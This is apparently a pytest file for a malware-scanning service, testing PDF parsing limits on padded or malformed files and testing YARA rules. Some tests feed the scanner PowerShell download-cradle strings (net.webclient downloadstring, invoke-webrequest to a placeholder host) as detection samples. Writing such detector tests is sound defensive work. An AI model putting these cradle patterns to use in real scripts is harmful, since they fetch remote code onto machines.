"""PDF and YARA scans on padded files: quick, quiet, and no lost hits."""

from __future__ import annotations

import logging
import time

import pytest

from verdict_api.analyzers import pdf, yara_scan

MiB = 1024 * 1024


def _pdf(unit: bytes, size: int) -> bytes:
    return (b"%PDF-1.4\n" + unit * (size // len(unit) + 1))[:size]


@pytest.mark.parametrize("unit", [b"startxref\n1\n", b"1 0 obj\n", b"xref\n0 1\n"])
def test_a_hostile_pdf_does_not_flood_the_log(caplog, unit: bytes) -> None:
    with caplog.at_level(logging.DEBUG):
        pdf.analyze(_pdf(unit, MiB // 4))
    assert [r for r in caplog.records if r.name.startswith("pypdf")] == []


@pytest.mark.parametrize("size", [MiB, 8 * MiB])
def test_unclosed_file_names_are_read_quickly(size: int) -> None:
    started = time.monotonic()
    info, _errors = pdf.analyze(_pdf(b"/F(", size))
    assert time.monotonic() - started < 1 + size / MiB * 0.25
    assert info.embedded_filenames == []


@pytest.mark.parametrize("length,found", [(255, True), (256, False)], ids=["at", "over"])
def test_file_name_length_limit(length: int, found: bool) -> None:
    info, _errors = pdf.analyze(_pdf(b"x", 16) + b"/F (" + b"n" * length + b")")
    assert bool(info.embedded_filenames) is found


def test_padding_that_times_out_one_rule_file_keeps_the_other_hits() -> None:
    pytest.importorskip("yara")
    padding = b"invoke-webrequest " * (16 * MiB // 18)
    hits, errors = yara_scan.scan(b"verdict-yara-selftest-marker\n" + padding)
    assert "Verdict_Selftest_Marker" in [h.rule for h in hits]
    assert all(e == "yara.match: TimeoutError" for e in errors)


def test_the_downloader_rule_still_fires() -> None:
    pytest.importorskip("yara")
    hits, errors = yara_scan.scan(b"(new-object net.webclient).downloadstring('x')")
    assert [h.rule for h in hits] == ["PowerShell_DownloadString"]
    assert errors == []


def _page_tree(kids: list[int], pages: int = 0, padding: int = 0) -> bytes:
    """A PDF whose page tree lists ``kids``; objects 3 to ``pages`` + 2 exist."""
    objects = {
        1: b"<</Type/Catalog/Pages 2 0 R>>",
        2: b"<</Type/Pages/Kids[%s]>>" % b" ".join(b"%d 0 R" % k for k in kids),
        **{n: b"<</Type/Page/Parent 2 0 R>>" for n in range(3, pages + 3)},
    }
    out = bytearray(b"%PDF-1.7\n%" + b"A" * padding + b"\n")
    offsets = {}
    for number, body in objects.items():
        offsets[number] = len(out)
        out += b"%d 0 obj\n%s\nendobj\n" % (number, body)
    start, size = len(out), max(objects) + 1
    out += b"xref\n0 %d\n0000000000 65535 f \n" % size
    out += b"".join(b"%010d 00000 n \n" % offsets[n] for n in range(1, size))
    out += b"trailer\n<</Size %d/Root 1 0 R>>\nstartxref\n%d\n%%%%EOF" % (size, start)
    return bytes(out)


def test_missing_pages_do_not_search_the_file_without_end(monkeypatch) -> None:
    # Each reference to an object that is not there makes pypdf search the file.
    monkeypatch.setattr(pdf, "_MAX_WALK_SECONDS", 1.0, raising=False)
    data = _page_tree(list(range(100, 3100)), padding=4 * MiB)
    started = time.monotonic()
    info, errors = pdf.analyze(data)
    assert time.monotonic() - started < 3
    assert info.page_count is None  # unknown, not "no pages"
    assert errors == ["pdf.page_count: time limit reached"]


@pytest.mark.parametrize("pages", [1, 1000])
def test_an_ordinary_page_tree_is_counted(pages: int) -> None:
    info, errors = pdf.analyze(_page_tree(list(range(3, pages + 3)), pages))
    assert info.page_count == pages
    assert errors == []


def test_a_few_missing_pages_are_not_an_error() -> None:
    info, errors = pdf.analyze(_page_tree([3, 100, 101], pages=1))
    assert info.page_count == 1
    assert errors == []


_CRADLE = b"(new-object net.webclient).downloadstring('x')"
_IWR = b"invoke-webrequest http://a.example.com/t -outfile t.bin"


@pytest.mark.parametrize("size", [8 * MiB, 24 * MiB])
def test_padding_does_not_switch_off_the_download_cradle(size: int) -> None:
    pytest.importorskip("yara")
    padding = b"invoke-webrequest " * (size // 18)
    hits, errors = yara_scan.scan(padding + _CRADLE)
    assert "PowerShell_DownloadString" in [h.rule for h in hits]
    assert all(e == "yara.match: TimeoutError" for e in errors)


@pytest.mark.parametrize("data", [_CRADLE, _IWR, _CRADLE + b"\n" + _IWR], ids=["a", "b", "both"])
def test_the_downloader_rule_is_reported_once_under_its_name(data: bytes) -> None:
    pytest.importorskip("yara")
    hits, errors = yara_scan.scan(data)
    assert [h.rule for h in hits] == ["PowerShell_DownloadString"]
    assert hits[0].meta["mitre"] == "T1105"
    assert errors == []
